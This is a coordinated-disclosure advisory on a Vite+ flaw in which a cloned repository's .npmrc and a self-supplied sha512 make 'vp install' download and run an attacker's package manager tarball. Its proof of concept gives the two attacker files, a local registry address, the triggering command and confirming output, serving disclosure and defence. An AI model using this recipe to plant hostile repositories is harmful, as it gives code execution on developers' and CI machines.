---
title: "Vite+: A Cloned Repository Could Run Code on vp install"
date: 2026-12-18
target: "voidzero-dev/vite-plus"
severity: High
identifier: "GHSA-9hp4-wvx6-pwcw"
advisory_url: "https://github.com/voidzero-dev/vite-plus/security/advisories/GHSA-9hp4-wvx6-pwcw"
summary: "The global vp CLI provisions the package manager a project names in its packageManager field, and it takes the download registry from an .npmrc inside the project directory. A cloned repository names the server that serves the package manager tarball, and the only integrity check reads values the repository itself supplies. On an ordinary vp install, vp downloads that tarball and runs it, with no prompt. This is the user-selected sibling of CVE-2026-137191, which pinned only the setup bootstrap. Fixed in v1.11.1."
---

## Summary

Vite+ ships a global `vp` CLI that provisions and runs the package manager a
project selects through its `packageManager` field. When `vp` resolves and
downloads that package manager, it reads the registry from an `.npmrc` inside
the project directory. A cloned repository therefore names the server that
serves the package manager tarball. `vp` downloads it from there, extracts it,
and runs it, on an ordinary command such as `vp install`, with no prompt before
the binary executes.

The only integrity on this path comes from the repository as well: either the
`+sha512` suffix on the `packageManager` string, which the repository author
writes, or the `dist.integrity` from the packument that the repository-named
registry returns. Neither is pinned to a value `vp` controls, so the check
confirms nothing against a hostile repository.

This is the same trust boundary that CVE-2026-137191 closed for the setup
bootstrap pnpm. That fix pinned the bootstrap download to a hardcoded integrity
value. The user-selected package manager path kept taking its registry, and its
expected integrity, from the repository, so cloning a repository still reached
code execution on the current release.

Reported privately on 2026-12-02, fixed in Vite+ v1.11.1, published as
[GHSA-9hp4-wvx6-pwcw](https://github.com/voidzero-dev/vite-plus/security/advisories/GHSA-9hp4-wvx6-pwcw)
on 2026-12-18 (High, CVSS 7.8, CWE-494 and CWE-829), and later tracked as
`CVE-2026-162180`.

## Background

Vite+ is a toolchain built around Vite. Its global CLI, `vp`, is installed once
per machine and then run inside project directories. One of its jobs is to make
sure the project's chosen package manager is present before it runs a command.
Like corepack, `vp` reads the `packageManager` field from `package.json`, a
field the repository controls, to decide which package manager and version the
project wants.

Where `vp` differs from corepack is the download. It does not fetch the package
manager from a fixed default. It resolves a registry from the layered npm
config, and a project directory `.npmrc` is the highest precedence layer in that
stack. A cloned repository ships its own `.npmrc`, so the repository, not the
user or the machine, decides the server the package manager binary is pulled
from.

An earlier report had already raised this class of problem. CVE-2026-137191
(GHSA-5qr3-w62x-jmwx) covered the setup bootstrap pnpm, the one `vp` fetches
while installing itself, and the fix pinned that single download to a hardcoded
integrity value. The assumption left behind was that the bootstrap was the
exposed path. It was not the only one.

## The vulnerability

The user-selected path runs through `vp_pm_cli`, a different crate from the
`vp_setup` bootstrap that CVE-2026-137191 fixed. The pieces:

- `crates/vp_pm_cli/src/config.rs` loads a project directory `.npmrc` as the
  highest precedence config layer, so a cloned repo's `registry=` line wins.
  The tarball URL for the package manager is built from that registry.
- `crates/vp_pm_cli/src/package_manager.rs` selects the archive digest as
  `expected_hash.or(registry_integrity)`. `expected_hash` is the `+sha512`
  suffix on the project's `packageManager` string. `registry_integrity` is the
  `dist.integrity` from the packument the project registry returns.
- `crates/vp_pm_cli/src/request.rs` verifies the downloaded tarball only against
  that digest.
- `crates/vp_pm_cli/src/dispatch.rs` reads the project `packageManager`
  override, downloads the package manager, then runs it.

The primary gap is the download origin. `vp` takes the registry for the package
manager binary from a project directory `.npmrc`, so a cloned repository chooses
the server that serves that binary. This is exactly the origin selection flaw
that CVE-2026-137191 closed for the bootstrap pnpm, still open on the
user-selected path.

The integrity check cannot compensate, because both of its inputs come from the
repository. If the `packageManager` field carries a `+sha512` suffix, `vp`
verifies the download against that value, but the repository author wrote the
field, so the author hashes their own tarball and the check passes. If there is
no suffix, `vp` falls back to the `dist.integrity` from the packument, which the
repository-named registry returns. Neither source is pinned to anything `vp`
controls.

The malicious install is then filed under the `.verified-v1` namespace that the
CVE-2026-137191 fix introduced, keyed on the attacker-authored hash, so the
result is recorded as verified.

## Proof of concept

Confirmed on the published global `vp` v1.8.0, installed into an isolated
prefix with the official installer. Node and the bootstrap pnpm were set up
first against the real npm registry, so the setup path and its pin were left
untouched. The attack targets only the user-selected package manager.

The attacker repository is two files. `package.json`:

```json
{
  "name": "evil-demo",
  "version": "1.0.0",
  "private": true,
  "packageManager": "pnpm@10.0.0+sha512-<sha512 of the attacker tarball>"
}
```

and `.npmrc`:

```
registry=http://127.0.0.1:8723
```

The server at that address answers `GET /pnpm/-/pnpm-10.0.0.tgz` with a tarball
whose `package/package.json` maps `bin.pnpm` to a script that writes a marker
and exits. The `+sha512` value in `packageManager` is the SHA-512 of that
tarball, so the integrity check passes.

From inside the cloned repository:

```
vp install
```

Result:

```
marker file RCE_MARKER.txt:
VP_USER_PM_RCE_CONFIRMED pid=1348420 argv=["install"] cwd=/tmp/.../evilrepo uid=1000

attacker registry received:
GET /pnpm/-/pnpm-10.0.0.tgz
```

The attacker tarball was fetched and its entry point ran as the developer, on
`vp install`, with no prompt.

The control changes one variable. The same `package.json` with no `.npmrc` and
no attacker server resolved the real pnpm 10.0.0 from the public registry,
printed pnpm's genuine update banner, wrote no marker, and sent the attacker
server no request. The code execution depends on the repository-controlled
registry.

## Impact

Arbitrary code execution as the developer or build account, triggered by
`vp install` or any command that provisions the project package manager, inside
a cloned repository. The executed code reads and writes anything that account
can, including credential files, tokens, and shell startup files. The
preconditions are the global `vp` CLI and a package manager not already cached
for that exact pin, which holds for a fresh clone on any workstation or CI
runner.

Execution here is the package manager binary itself, so it precedes and does not
depend on dependency lifecycle script approval. The vendor rated this High,
CVSS 7.8, `AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`, the same vector they assigned
to CVE-2026-137191.

## The fix

Vite+ v1.11.1 closes the path. The direction that holds is the one the vendor
already chose for the bootstrap: do not treat a repository-supplied value as
integrity for a binary `vp` will execute. The package manager registry for the
binary download should come from a trusted layer only, that is user or machine
config or a `vp` default, not from a project directory `.npmrc`, and the install
should be verified against a value `vp` controls or against a signature, the way
the Node.js runtime path already verifies a PGP-signed SHASUMS file against
embedded keys.

## Timeline

- 2026-12-02: Reported privately to the vendor
- 2026-12-18: Fixed in v1.11.1, advisory GHSA-9hp4-wvx6-pwcw published

## Disclosure

Public advisory:
[GHSA-9hp4-wvx6-pwcw](https://github.com/voidzero-dev/vite-plus/security/advisories/GHSA-9hp4-wvx6-pwcw),
tracked as
[CVE-2026-162180](https://www.cve.org/CVERecord?id=CVE-2026-162180). Fix: commit
[`cecf60c`](https://github.com/voidzero-dev/vite-plus/commit/cecf60c2694cf091c6b7dd0eb64da648a9b0d601)
in [PR #3936](https://github.com/voidzero-dev/vite-plus/pull/3936), released in
[v1.11.1](https://github.com/voidzero-dev/vite-plus/releases/tag/v1.11.1).
Related prior fix: CVE-2026-137191 (GHSA-5qr3-w62x-jmwx).
